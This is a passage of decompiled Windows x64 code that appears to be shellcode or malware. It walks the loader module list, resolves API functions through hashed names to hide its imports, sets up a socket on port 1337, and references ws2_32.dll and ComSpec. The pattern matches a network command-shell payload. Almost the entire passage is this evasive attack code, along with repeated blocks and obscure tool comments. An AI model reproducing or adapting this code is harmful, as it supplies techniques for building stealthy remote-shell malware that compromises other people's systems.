  sub_18004f60e();
  frame.f_18 = v58;
  frame.f_10 = v57;
  sub_180050caf(0);
  v59 = (void **)SECOND_GIVEN();
  v60 = *(void **)((__int64)v59[3] + 0x20);
  while (true) {
    v61 = part1_FUN_180032701(v60,&v62,&v63);
    v64 = *(_DWORD *)(v63 + 60);
    if (*(_WORD *)(v63 + (unsigned __int64)v64 + 24) == 523) {
      v65 = *(_DWORD *)(v63 + (unsigned __int64)v64 + 136);
      if (v65 != 0) {
        v66 = v63 + v65;
        v67 = (int *)(v66 + 24);
        v68 = (int *)(v66 + 32);
        v69 = (unsigned int)*v68;
        for (v70 = (unsigned int)*v67; v70 != 0; v70--) {
          v71 = part2_FUN_180032701(v63, v70, v69);
          if ((((unsigned int)v71 << 24 | (unsigned int)v71 >> 8) << 27 | ((unsigned int)v71 << 24 | (unsigned int)v71 >> 8) >> 5) + ((((unsigned int)v61 << 22 | (unsigned int)v61 >> 10) << 29 | ((unsigned int)v61 << 22 | (unsigned int)v61 >> 10) >> 3) + (unsigned int)v62) == -0x1aac5ba8) {
            goto LAB_180044870_71;
          }
        }
      }
    }
    v60 = v60->f_0;
  }
LAB_180044870_71:
  v72 = v63 + v65;
  v73 = (int *)(v72 + 36);
  v74 = (int *)(v72 + 28);
  v75 = (int *)(v63 + (((unsigned __int64)v70 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v63 + (v70 * 2 + (unsigned __int64)(unsigned int)*v73) - 2)) * 4 + (unsigned __int64)(unsigned int)*v74));
  v76 = (*(code *)(__int64)(v63 + (unsigned __int64)(unsigned int)*v75))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v77 = frame.f_10;
  v78 = frame.f_18;
  *(__int64 *)(frame.f_70 + 48) = v76;
  if (v76 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v78;
  frame.f_10 = v77;
  sub_180050caf(0);
  v79 = (void **)SECOND_GIVEN();
  v80 = *(void **)((__int64)v79[3] + 0x20);
  while (true) {
    v81 = part1_FUN_180032701(v80,&v82,&v83);
    v84 = *(_DWORD *)(v83 + 60);
    if (*(_WORD *)(v83 + (unsigned __int64)v84 + 24) == 523) {
      v85 = *(_DWORD *)(v83 + (unsigned __int64)v84 + 136);
      if (v85 != 0) {
        v86 = v83 + v85;
        v87 = (int *)(v86 + 24);
        v88 = (int *)(v86 + 32);
        v89 = (unsigned int)*v88;
        for (v90 = (unsigned int)*v87; v90 != 0; v90--) {
          v91 = part2_FUN_180032701(v83, v90, v89);
          if ((((unsigned int)v91 << 24 | (unsigned int)v91 >> 8) << 27 | ((unsigned int)v91 << 24 | (unsigned int)v91 >> 8) >> 5) + ((((unsigned int)v81 << 22 | (unsigned int)v81 >> 10) << 29 | ((unsigned int)v81 << 22 | (unsigned int)v81 >> 10) >> 3) + (unsigned int)v82) == -0x1aac5ba8) {
            goto LAB_180044870_89;
          }
        }
      }
    }
    v80 = v80->f_0;
  }
LAB_180044870_89:
  v92 = v83 + v85;
  v93 = (int *)(v92 + 36);
  v94 = (int *)(v92 + 28);
  v95 = (int *)(v83 + (((unsigned __int64)v90 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v83 + (v90 * 2 + (unsigned __int64)(unsigned int)*v93) - 2)) * 4 + (unsigned __int64)(unsigned int)*v94));
  v96 = (*(code *)(__int64)(v83 + (unsigned __int64)(unsigned int)*v95))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v97 = frame.f_10;
  v98 = frame.f_18;
  *(__int64 *)(frame.f_70 + 56) = v96;
  if (v96 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v98;
  frame.f_10 = v97;
  sub_180050caf(0);
  v99 = (void **)SECOND_GIVEN();
  v100 = *(void **)((__int64)v99[3] + 0x20);
  while (true) {
    v101 = part1_FUN_180032701(v100,&v102,&v103);
    v104 = *(_DWORD *)(v103 + 60);
    if (*(_WORD *)(v103 + (unsigned __int64)v104 + 24) == 523) {
      v105 = *(_DWORD *)(v103 + (unsigned __int64)v104 + 136);
      if (v105 != 0) {
        v106 = v103 + v105;
        v107 = (int *)(v106 + 24);
        v108 = (int *)(v106 + 32);
        v109 = (unsigned int)*v108;
        for (v110 = (unsigned int)*v107; v110 != 0; v110--) {
          v111 = part2_FUN_180032701(v103, v110, v109);
          if ((((unsigned int)v111 << 24 | (unsigned int)v111 >> 8) << 27 | ((unsigned int)v111 << 24 | (unsigned int)v111 >> 8) >> 5) + ((((unsigned int)v101 << 22 | (unsigned int)v101 >> 10) << 29 | ((unsigned int)v101 << 22 | (unsigned int)v101 >> 10) >> 3) + (unsigned int)v102) == -0x1aac5ba8) {
            goto LAB_180044870_107;
          }
        }
      }
    }
    v100 = v100->f_0;
  }
LAB_180044870_107:
  v112 = v103 + v105;
  v113 = (int *)(v112 + 36);
  v114 = (int *)(v112 + 28);
  v115 = (int *)(v103 + (((unsigned __int64)v110 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v103 + (v110 * 2 + (unsigned __int64)(unsigned int)*v113) - 2)) * 4 + (unsigned __int64)(unsigned int)*v114));
  v116 = (*(code *)(__int64)(v103 + (unsigned __int64)(unsigned int)*v115))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v117 = frame.f_10;
  v118 = frame.f_18;
  *(__int64 *)(frame.f_70 + 80) = v116;
  if (v116 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_18 = v118;
  frame.f_10 = v117;
  sub_180050caf((unsigned __int64)v116 & 0xffffffffffff0000ULL | (unsigned __int64)514);
  v119 = (void **)SECOND_GIVEN();
  v120 = *(void **)((__int64)v119[3] + 0x20);
  while (true) {
    v121 = part1_FUN_180032701(v120,&v122,&v123);
    v124 = *(_DWORD *)(v123 + 60);
    if (*(_WORD *)(v123 + (unsigned __int64)v124 + 24) == 523) {
      v125 = *(_DWORD *)(v123 + (unsigned __int64)v124 + 136);
      if (v125 != 0) {
        v126 = v123 + v125;
        v127 = (int *)(v126 + 24);
        v128 = (int *)(v126 + 32);
        v129 = (unsigned int)*v128;
        for (v130 = (unsigned int)*v127; v130 != 0; v130--) {
          v131 = part2_FUN_180032701(v123, v130, v129);
          if ((((unsigned int)v131 << 24 | (unsigned int)v131 >> 8) << 27 | ((unsigned int)v131 << 24 | (unsigned int)v131 >> 8) >> 5) + ((((unsigned int)v121 << 22 | (unsigned int)v121 >> 10) << 29 | ((unsigned int)v121 << 22 | (unsigned int)v121 >> 10) >> 3) + (unsigned int)v122) == 0x6b8029) {
            goto LAB_180044870_125;
          }
        }
      }
    }
    v120 = v120->f_0;
  }
LAB_180044870_125:
  v132 = v123 + v125;
  v133 = (int *)(v132 + 36);
  v134 = (int *)(v132 + 28);
  v135 = (int *)(v123 + (((unsigned __int64)v130 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v123 + (v130 * 2 + (unsigned __int64)(unsigned int)*v133) - 2)) * 4 + (unsigned __int64)(unsigned int)*v134));
  v136 = (*(code *)(__int64)(v123 + (unsigned __int64)(unsigned int)*v135))(0, 0, 4096, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v137 = frame.f_10;
  v138 = frame.f_18;
  if ((int)v136 != 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_878 = 24;
  frame.f_888 = 1;
  frame.f_880 = 0;
  frame.f_18 = v138;
  frame.f_10 = v137;
  sub_180050caf(frame.f_70 + 24);
  v139 = (void **)SECOND_GIVEN();
  v140 = *(void **)((__int64)v139[3] + 0x20);
  while (true) {
    v141 = part1_FUN_180032701(v140,&v142,&v143);
    v144 = *(_DWORD *)(v143 + 60);
    if (*(_WORD *)(v143 + (unsigned __int64)v144 + 24) == 523) {
      v145 = *(_DWORD *)(v143 + (unsigned __int64)v144 + 136);
      if (v145 != 0) {
        v146 = v143 + v145;
        v147 = (int *)(v146 + 24);
        v148 = (int *)(v146 + 32);
        v149 = (unsigned int)*v148;
        for (v150 = (unsigned int)*v147; v150 != 0; v150--) {
          v151 = part2_FUN_180032701(v143, v150, v149);
          if ((((unsigned int)v151 << 24 | (unsigned int)v151 >> 8) << 27 | ((unsigned int)v151 << 24 | (unsigned int)v151 >> 8) >> 5) + ((((unsigned int)v141 << 22 | (unsigned int)v141 >> 10) << 29 | ((unsigned int)v141 << 22 | (unsigned int)v141 >> 10) >> 3) + (unsigned int)v142) == 0xeafcf3e) {
            goto LAB_180044870_142;
          }
        }
      }
    }
    v140 = v140->f_0;
  }
LAB_180044870_142:
  v152 = v143 + v145;
  v153 = (int *)(v152 + 36);
  v154 = (int *)(v152 + 28);
  v155 = (int *)(v143 + (((unsigned __int64)v150 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v143 + (v150 * 2 + (unsigned __int64)(unsigned int)*v153) - 2)) * 4 + (unsigned __int64)(unsigned int)*v154));
  v156 = (*(code *)(__int64)(v143 + (unsigned __int64)(unsigned int)*v155))(0, 0,(__int64)&frame + 0x878, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v157 = frame.f_10;
  v158 = frame.f_18;
  if ((int)v156 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_878 = 24;
  frame.f_888 = 1;
  frame.f_880 = 0;
  frame.f_18 = v158;
  frame.f_10 = v157;
  sub_180050caf(frame.f_70 + 16);
  v159 = (void **)SECOND_GIVEN();
  v160 = *(void **)((__int64)v159[3] + 0x20);
  while (true) {
    v161 = part1_FUN_180032701(v160,&v162,&v163);
    v164 = *(_DWORD *)(v163 + 60);
    if (*(_WORD *)(v163 + (unsigned __int64)v164 + 24) == 523) {
      v165 = *(_DWORD *)(v163 + (unsigned __int64)v164 + 136);
      if (v165 != 0) {
        v166 = v163 + v165;
        v167 = (int *)(v166 + 24);
        v168 = (int *)(v166 + 32);
        v169 = (unsigned int)*v168;
        for (v170 = (unsigned int)*v167; v170 != 0; v170--) {
          v171 = part2_FUN_180032701(v163, v170, v169);
          if ((((unsigned int)v171 << 24 | (unsigned int)v171 >> 8) << 27 | ((unsigned int)v171 << 24 | (unsigned int)v171 >> 8) >> 5) + ((((unsigned int)v161 << 22 | (unsigned int)v161 >> 10) << 29 | ((unsigned int)v161 << 22 | (unsigned int)v161 >> 10) >> 3) + (unsigned int)v162) == 0xeafcf3e) {
            goto LAB_180044870_160;
          }
        }
      }
    }
    v160 = v160->f_0;
  }
LAB_180044870_160:
  v172 = v163 + v165;
  v173 = (int *)(v172 + 36);
  v174 = (int *)(v172 + 28);
  v175 = (int *)(v163 + (((unsigned __int64)v170 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v163 + (v170 * 2 + (unsigned __int64)(unsigned int)*v173) - 2)) * 4 + (unsigned __int64)(unsigned int)*v174));
  v176 = (*(code *)(__int64)(v163 + (unsigned __int64)(unsigned int)*v175))(0, 0,(__int64)&frame + 0x878, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v177 = frame.f_10;
  v178 = frame.f_18;
  if ((int)v176 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  sub_1800445ad();
  frame.f_18 = v178;
  frame.f_10 = v177;
  sub_180050caf(2);
  v179 = (void **)SECOND_GIVEN();
  v180 = *(void **)((__int64)v179[3] + 0x20);
  while (true) {
    v181 = part1_FUN_180032701(v180,&v182,&v183);
    v184 = *(_DWORD *)(v183 + 60);
    if (*(_WORD *)(v183 + (unsigned __int64)v184 + 24) == 523) {
      v185 = *(_DWORD *)(v183 + (unsigned __int64)v184 + 136);
      if (v185 != 0) {
        v186 = v183 + v185;
        v187 = (int *)(v186 + 24);
        v188 = (int *)(v186 + 32);
        v189 = (unsigned int)*v188;
        for (v190 = (unsigned int)*v187; v190 != 0; v190--) {
          v191 = part2_FUN_180032701(v183, v190, v189);
          if ((((unsigned int)v191 << 24 | (unsigned int)v191 >> 8) << 27 | ((unsigned int)v191 << 24 | (unsigned int)v191 >> 8) >> 5) + ((((unsigned int)v181 << 22 | (unsigned int)v181 >> 10) << 29 | ((unsigned int)v181 << 22 | (unsigned int)v181 >> 10) >> 3) + (unsigned int)v182) == -0x127c1646) {
            goto LAB_180044870_178;
          }
        }
      }
    }
    v180 = v180->f_0;
  }
LAB_180044870_178:
  v192 = v183 + v185;
  v193 = (int *)(v192 + 36);
  v194 = (int *)(v192 + 28);
  v195 = (int *)(v183 + (((unsigned __int64)v190 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v183 + (v190 * 2 + (unsigned __int64)(unsigned int)*v193) - 2)) * 4 + (unsigned __int64)(unsigned int)*v194));
  v196 = (*(code *)(__int64)(v183 + (unsigned __int64)(unsigned int)*v195))(0, 0, 6, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v197 = frame.f_10;
  v198 = frame.f_18;
  *(__int64 *)frame.f_70 = (int)v196;
  if ((int)v196 == -1) {
    UNRECOVERED();
  }
  frame.f_8d8 = 2;
  frame.f_8dc = 0;
  frame.f_8da = 14597;
  frame.f_18 = v198;
  frame.f_10 = v197;
  sub_180050caf((__int64)(int)v196);
  v199 = (void **)SECOND_GIVEN();
  v200 = *(void **)((__int64)v199[3] + 0x20);
  while (true) {
    v201 = part1_FUN_180032701(v200,&v202,&v203);
    v204 = *(_DWORD *)(v203 + 60);
    if (*(_WORD *)(v203 + (unsigned __int64)v204 + 24) == 523) {
      v205 = *(_DWORD *)(v203 + (unsigned __int64)v204 + 136);
      if (v205 != 0) {
        v206 = v203 + v205;
        v207 = (int *)(v206 + 24);
        v208 = (int *)(v206 + 32);
        v209 = (unsigned int)*v208;
        for (v210 = (unsigned int)*v207; v210 != 0; v210--) {
          v211 = part2_FUN_180032701(v203, v210, v209);
          if ((((unsigned int)v211 << 24 | (unsigned int)v211 >> 8) << 27 | ((unsigned int)v211 << 24 | (unsigned int)v211 >> 8) >> 5) + ((((unsigned int)v201 << 22 | (unsigned int)v201 >> 10) << 29 | ((unsigned int)v201 << 22 | (unsigned int)v201 >> 10) >> 3) + (unsigned int)v202) == 0x6737dbc2) {
            goto LAB_180044870_196;
          }
        }
      }
    }
    v200 = v200->f_0;
  }
LAB_180044870_196:
  v212 = v203 + v205;
  v213 = (int *)(v212 + 36);
  v214 = (int *)(v212 + 28);
  v215 = (int *)(v203 + (((unsigned __int64)v210 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v203 + (v210 * 2 + (unsigned __int64)(unsigned int)*v213) - 2)) * 4 + (unsigned __int64)(unsigned int)*v214));
  v216 = (*(code *)(__int64)(v203 + (unsigned __int64)(unsigned int)*v215))(0, 0, 16, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  frame.f_78 = (int)v216;
  if ((int)v216 != 0) {
    UNRECOVERED();
  }
  sub_180050caf(0xfffffff5LL);
  v217 = (void **)SECOND_GIVEN();
  v218 = *(void **)((__int64)v217[3] + 0x20);
  while (true) {
    v219 = part1_FUN_180032701(v218,&v220,&v221);
    v222 = *(_DWORD *)(v221 + 60);
    if (*(_WORD *)(v221 + (unsigned __int64)v222 + 24) == 523) {
      v223 = *(_DWORD *)(v221 + (unsigned __int64)v222 + 136);
      if (v223 != 0) {
        v224 = v221 + v223;
        v225 = (int *)(v224 + 24);
        v226 = (int *)(v224 + 32);
        v227 = (unsigned int)*v226;
        for (v228 = (unsigned int)*v225; v228 != 0; v228--) {
          v229 = part2_FUN_180032701(v221, v228, v227);
          if ((((unsigned int)v229 << 24 | (unsigned int)v229 >> 8) << 27 | ((unsigned int)v229 << 24 | (unsigned int)v229 >> 8) >> 5) + ((((unsigned int)v219 << 22 | (unsigned int)v219 >> 10) << 29 | ((unsigned int)v219 << 22 | (unsigned int)v219 >> 10) >> 3) + (unsigned int)v220) == 0x53cabb18) {
            goto LAB_180044870_213;
          }
        }
      }
    }
    v218 = v218->f_0;
  }
LAB_180044870_213:
  v230 = v221 + v223;
  v231 = (int *)(v230 + 36);
  v232 = (int *)(v230 + 28);
  v233 = (int *)(v221 + (((unsigned __int64)v228 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v221 + (v228 * 2 + (unsigned __int64)(unsigned int)*v231) - 2)) * 4 + (unsigned __int64)(unsigned int)*v232));
  v234 = (*(code *)(__int64)(v221 + (unsigned __int64)(unsigned int)*v233))();
  frame.f_8 = v234;
  *(int *)&frame = 0;
  if (v234 == -1) {
    UNRECOVERED();
  }
  sub_180050caf(v234);
  v235 = (void **)SECOND_GIVEN();
  v236 = *(void **)((__int64)v235[3] + 0x20);
  while (true) {
    v237 = part1_FUN_180032701(v236,&v238,&v239);
    v240 = *(_DWORD *)(v239 + 60);
    if (*(_WORD *)(v239 + (unsigned __int64)v240 + 24) == 523) {
      v241 = *(_DWORD *)(v239 + (unsigned __int64)v240 + 136);
      if (v241 != 0) {
        v242 = v239 + v241;
        v243 = (int *)(v242 + 24);
        v244 = (int *)(v242 + 32);
        v245 = (unsigned int)*v244;
        for (v246 = (unsigned int)*v243; v246 != 0; v246--) {
          v247 = part2_FUN_180032701(v239, v246, v245);
          if ((((unsigned int)v247 << 24 | (unsigned int)v247 >> 8) << 27 | ((unsigned int)v247 << 24 | (unsigned int)v247 >> 8) >> 5) + ((((unsigned int)v237 << 22 | (unsigned int)v237 >> 10) << 29 | ((unsigned int)v237 << 22 | (unsigned int)v237 >> 10) >> 3) + (unsigned int)v238) == 0x5dcb5d71) {
            goto LAB_180044870_231;
          }
        }
      }
    }
    v236 = v236->f_0;
  }
LAB_180044870_231:
  v248 = v239 + v241;
  v249 = (int *)(v248 + 36);
  v250 = (int *)(v248 + 28);
  v251 = (int *)(v239 + (((unsigned __int64)v246 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v239 + (v246 * 2 + (unsigned __int64)(unsigned int)*v249) - 2)) * 4 + (unsigned __int64)(unsigned int)*v250));
  (*(code *)(__int64)(v239 + (unsigned __int64)(unsigned int)*v251))(0, 0, 3586,&frame);
  sub_180021fba();
  sub_180050caf(*(__int64 *)frame.f_70);
  v252 = (void **)SECOND_GIVEN();
  v253 = *(void **)((__int64)v252[3] + 0x20);
  while (true) {
    v254 = part1_FUN_180032701(v253,&v255,&v256);
    v257 = *(_DWORD *)(v256 + 60);
    if (*(_WORD *)(v256 + (unsigned __int64)v257 + 24) == 523) {
      v258 = *(_DWORD *)(v256 + (unsigned __int64)v257 + 136);
      if (v258 != 0) {
        v259 = v256 + v258;
        v260 = (int *)(v259 + 24);
        v261 = (int *)(v259 + 32);
        v262 = (unsigned int)*v261;
        for (v263 = (unsigned int)*v260; v263 != 0; v263--) {
          v264 = part2_FUN_180032701(v256, v263, v262);
          if ((((unsigned int)v264 << 24 | (unsigned int)v264 >> 8) << 27 | ((unsigned int)v264 << 24 | (unsigned int)v264 >> 8) >> 5) + ((((unsigned int)v254 << 22 | (unsigned int)v254 >> 10) << 29 | ((unsigned int)v254 << 22 | (unsigned int)v254 >> 10) >> 3) + (unsigned int)v255) == -0xc71649) {
            goto LAB_180044870_247;
          }
        }
      }
    }
    v253 = v253->f_0;
  }
LAB_180044870_247:
  v265 = v256 + v258;
  v266 = (int *)(v265 + 36);
  v267 = (int *)(v265 + 28);
  v268 = (int *)(v256 + (((unsigned __int64)v263 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v256 + (v263 * 2 + (unsigned __int64)(unsigned int)*v266) - 2)) * 4 + (unsigned __int64)(unsigned int)*v267));
  v269 = frame.f_0;
  (*(code *)(__int64)(v256 + (unsigned __int64)(unsigned int)*v268))(0, 0, 0, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v270 = *(__int64 *)frame.f_70;
  frame.f_0 = v269;
  sub_180050caf(v270);
  v271 = (void **)SECOND_GIVEN();
  v272 = *(void **)((__int64)v271[3] + 0x20);
  while (true) {
    v273 = part1_FUN_180032701(v272,&v274,&v275);
    v276 = *(_DWORD *)(v275 + 60);
    if (*(_WORD *)(v275 + (unsigned __int64)v276 + 24) == 523) {
      v277 = *(_DWORD *)(v275 + (unsigned __int64)v276 + 136);
      if (v277 != 0) {
        v278 = v275 + v277;
        v279 = (int *)(v278 + 24);
        v280 = (int *)(v278 + 32);
        v281 = (unsigned int)*v280;
        v282 = (unsigned int)*v279;
        while (v282 != 0) {
          v283 = part2_FUN_180032701(v275, v282, v281);
          v282--;
          if ((((unsigned int)v283 << 24 | (unsigned int)v283 >> 8) << 27 | ((unsigned int)v283 << 24 | (unsigned int)v283 >> 8) >> 5) + ((((unsigned int)v273 << 22 | (unsigned int)v273 >> 10) << 29 | ((unsigned int)v273 << 22 | (unsigned int)v273 >> 10) >> 3) + (unsigned int)v274) == -0x1ec4138c) {
            goto LAB_180044870_263;
          }
        }
      }
    }
    v272 = v272->f_0;
  }
LAB_180044870_263:
  UNRECOVERED();
}

// function at 0x3cede, read from the machine it runs on
// a way not written: code nobody can read, at 0x2f783
// a way not written: code nobody can read, at 0x5fb07
// a way not written: code nobody can read, at 0x306b1
// a way not written: code nobody can read, at 0x61abe
// a way not written: code nobody can read, at 0x490f5
// a way not written: code nobody can read, at 0xc50e
// a way not written: code nobody can read, at 0x1fbca
// a way not written: code nobody can read, at 0x1385c
// a way not written: code nobody can read, at 0x1131e
// a way not written: code nobody can read, at 0x1adea
// a way not written: it goes where nobody can say, at 0x6080b
// a way not written: code nobody can read, at 0x47db7
// a way not written: code nobody can read, at 0x58144

static int part1_FUN_18003cede(struct_13 *a1, unsigned __int8 *a2, unsigned __int8 **a3)
{
  unsigned __int8 v1;
  __int64 v2;
  unsigned __int8 *v3;
  int v4;
  unsigned __int8 *v5;

  v1 = *a2;
  v2 = a1->f_4a;
  v3 = (_BYTE *)a1->f_50;
  v4 = 0;
  while (true) {
    if ((char)*v3 < 'a') {
      v1 = *v3;
    }
    else {
      v1 = (unsigned __int8)(*v3 - 32);
    }
    if (v2 == 1) {
      break;
    }
    v2--;
    v3++;
    v4 = (((unsigned int)v4 << 22 | (unsigned int)v4 >> 10) << 29 | ((unsigned int)v4 << 22 | (unsigned int)v4 >> 10) >> 3) + (unsigned int)v1;
  }
  v5 = (_BYTE *)a1->f_20;
  *a2 = v1;
  *a3 = v5;
  return v4;
}


static int part2_FUN_18003cede(_BYTE *a1, __int64 a2, unsigned int a3)
{
  unsigned __int8 *v1;
  int v2;

  v1 = a1 + *(_DWORD *)(a1 + (a2 * 4 + (unsigned __int64)a3) - 4);
  v2 = 0;
  while (*v1 != 0) {
    v2 = (((unsigned int)v2 << 24 | (unsigned int)v2 >> 8) << 27 | ((unsigned int)v2 << 24 | (unsigned int)v2 >> 8) >> 5) + (unsigned int)*v1;
    v1++;
  }
  return v2;
}


void sub_18003cede(_QWORD a1, _QWORD a2, _QWORD a3, _QWORD a4)
{
  typedef struct {
    __int64 f_0;
    __int64 f_8;
    __int64 f_10;
    __int64 f_18;
    __int64 f_20;
    __int64 f_28;
    __int64 f_30;
    __int64 f_38;
    __int64 f_40;
    __int64 f_48;
    unsigned __int8 unknown_50[32];
    __int64 f_70;
    int f_78;
    unsigned __int8 unknown_7c[2044];
    int f_878;
    unsigned __int8 unknown_87c[4];
    __int64 f_880;
    int f_888;
    unsigned __int8 unknown_88c[4];
    __int64 f_890;
    __int64 f_898;
    unsigned __int8 unknown_8a0[32];
    int f_8c0;
    unsigned __int8 unknown_8c4[20];
    unsigned __int16 f_8d8;
    unsigned __int16 f_8da;
    int f_8dc;
    unsigned __int8 unknown_8e0[1096];
  } LocalFrame;
  void **v1;
  struct_13 *v2;
  int v3;
  unsigned __int8 v4;
  unsigned __int8 *v5;
  unsigned int v6;
  unsigned int v7;
  unsigned __int8 *v8;
  int *v9;
  int *v10;
  unsigned int v11;
  __int64 v12;
  int v13;
  unsigned __int8 *v14;
  int *v15;
  int *v16;
  int *v17;
  __int64 v18;
  void **v19;
  struct_13 *v20;
  int v21;
  unsigned __int8 v22;
  unsigned __int8 *v23;
  unsigned int v24;
  unsigned int v25;
  unsigned __int8 *v26;
  int *v27;
  int *v28;
  unsigned int v29;
  __int64 v30;
  int v31;
  unsigned __int8 *v32;
  int *v33;
  int *v34;
  int *v35;
  __int64 v36;
  __int64 v37;
  __int64 v38;
  void **v39;
  struct_13 *v40;
  int v41;
  unsigned __int8 v42;
  unsigned __int8 *v43;
  unsigned int v44;
  unsigned int v45;
  unsigned __int8 *v46;
  int *v47;
  int *v48;
  unsigned int v49;
  __int64 v50;
  int v51;
  unsigned __int8 *v52;
  int *v53;
  int *v54;
  int *v55;
  __int64 v56;
  __int64 v57;
  __int64 v58;
  void **v59;
  struct_13 *v60;
  int v61;
  unsigned __int8 v62;
  unsigned __int8 *v63;
  unsigned int v64;
  unsigned int v65;
  unsigned __int8 *v66;
  int *v67;
  int *v68;
  unsigned int v69;
  __int64 v70;
  int v71;
  unsigned __int8 *v72;
  int *v73;
  int *v74;
  int *v75;
  __int64 v76;
  __int64 v77;
  __int64 v78;
  void **v79;
  struct_13 *v80;
  int v81;
  unsigned __int8 v82;
  unsigned __int8 *v83;
  unsigned int v84;
  unsigned int v85;
  unsigned __int8 *v86;
  int *v87;
  int *v88;
  unsigned int v89;
  __int64 v90;
  int v91;
  unsigned __int8 *v92;
  int *v93;
  int *v94;
  int *v95;
  __int64 v96;
  __int64 v97;
  __int64 v98;
  void **v99;
  struct_13 *v100;
  int v101;
  unsigned __int8 v102;
  unsigned __int8 *v103;
  unsigned int v104;
  unsigned int v105;
  unsigned __int8 *v106;
  int *v107;
  int *v108;
  unsigned int v109;
  __int64 v110;
  int v111;
  unsigned __int8 *v112;
  int *v113;
  int *v114;
  int *v115;
  __int64 v116;
  __int64 v117;
  __int64 v118;
  void **v119;
  struct_13 *v120;
  int v121;
  unsigned __int8 v122;
  unsigned __int8 *v123;
  unsigned int v124;
  unsigned int v125;
  unsigned __int8 *v126;
  int *v127;
  int *v128;
  unsigned int v129;
  __int64 v130;
  int v131;
  unsigned __int8 *v132;
  int *v133;
  int *v134;
  int *v135;
  __int64 v136;
  __int64 v137;
  __int64 v138;
  void **v139;
  struct_13 *v140;
  int v141;
  unsigned __int8 v142;
  unsigned __int8 *v143;
  unsigned int v144;
  unsigned int v145;
  unsigned __int8 *v146;
  int *v147;
  int *v148;
  unsigned int v149;
  __int64 v150;
  int v151;
  unsigned __int8 *v152;
  int *v153;
  int *v154;
  int *v155;
  __int64 v156;
  __int64 v157;
  __int64 v158;
  void **v159;
  struct_13 *v160;
  int v161;
  unsigned __int8 v162;
  unsigned __int8 *v163;
  unsigned int v164;
  unsigned int v165;
  unsigned __int8 *v166;
  int *v167;
  int *v168;
  unsigned int v169;
  __int64 v170;
  int v171;
  unsigned __int8 *v172;
  int *v173;
  int *v174;
  int *v175;
  __int64 v176;
  __int64 v177;
  __int64 v178;
  void **v179;
  struct_13 *v180;
  int v181;
  unsigned __int8 v182;
  unsigned __int8 *v183;
  unsigned int v184;
  unsigned int v185;
  unsigned __int8 *v186;
  int *v187;
  int *v188;
  unsigned int v189;
  __int64 v190;
  int v191;
  unsigned __int8 *v192;
  int *v193;
  int *v194;
  int *v195;
  __int64 v196;
  __int64 v197;
  __int64 v198;
  void **v199;
  struct_13 *v200;
  int v201;
  unsigned __int8 v202;
  unsigned __int8 *v203;
  unsigned int v204;
  unsigned int v205;
  unsigned __int8 *v206;
  int *v207;
  int *v208;
  unsigned int v209;
  __int64 v210;
  int v211;
  unsigned __int8 *v212;
  int *v213;
  int *v214;
  int *v215;
  __int64 v216;
  void **v217;
  struct_13 *v218;
  int v219;
  unsigned __int8 v220;
  unsigned __int8 *v221;
  unsigned int v222;
  unsigned int v223;
  unsigned __int8 *v224;
  int *v225;
  int *v226;
  unsigned int v227;
  __int64 v228;
  int v229;
  unsigned __int8 *v230;
  int *v231;
  int *v232;
  int *v233;
  __int64 v234;
  void **v235;
  struct_13 *v236;
  int v237;
  unsigned __int8 v238;
  unsigned __int8 *v239;
  unsigned int v240;
  unsigned int v241;
  unsigned __int8 *v242;
  int *v243;
  int *v244;
  unsigned int v245;
  __int64 v246;
  int v247;
  unsigned __int8 *v248;
  int *v249;
  int *v250;
  int *v251;
  void **v252;
  struct_13 *v253;
  int v254;
  unsigned __int8 v255;
  unsigned __int8 *v256;
  unsigned int v257;
  unsigned int v258;
  unsigned __int8 *v259;
  int *v260;
  int *v261;
  unsigned int v262;
  __int64 v263;
  int v264;
  unsigned __int8 *v265;
  int *v266;
  int *v267;
  int *v268;
  __int64 v269;
  __int64 v270;
  void **v271;
  struct_13 *v272;
  int v273;
  unsigned __int8 v274;
  unsigned __int8 *v275;
  unsigned int v276;
  unsigned int v277;
  unsigned __int8 *v278;
  int *v279;
  int *v280;
  unsigned int v281;
  __int64 v282;
  int v283;
  LocalFrame frame;

  frame.f_8c0 = 0;
  memcpy((char *)((__int64)&frame + 0x88),"ws2_32.dll", 11);
  memcpy((char *)((__int64)&frame + 0x98),"user32.dll", 11);
  memcpy((char *)((__int64)&frame + 0x80),"ComSpec", 8);
  memcpy((char *)((__int64)&frame + 0xa8),"SYSTEMROOT", 11);
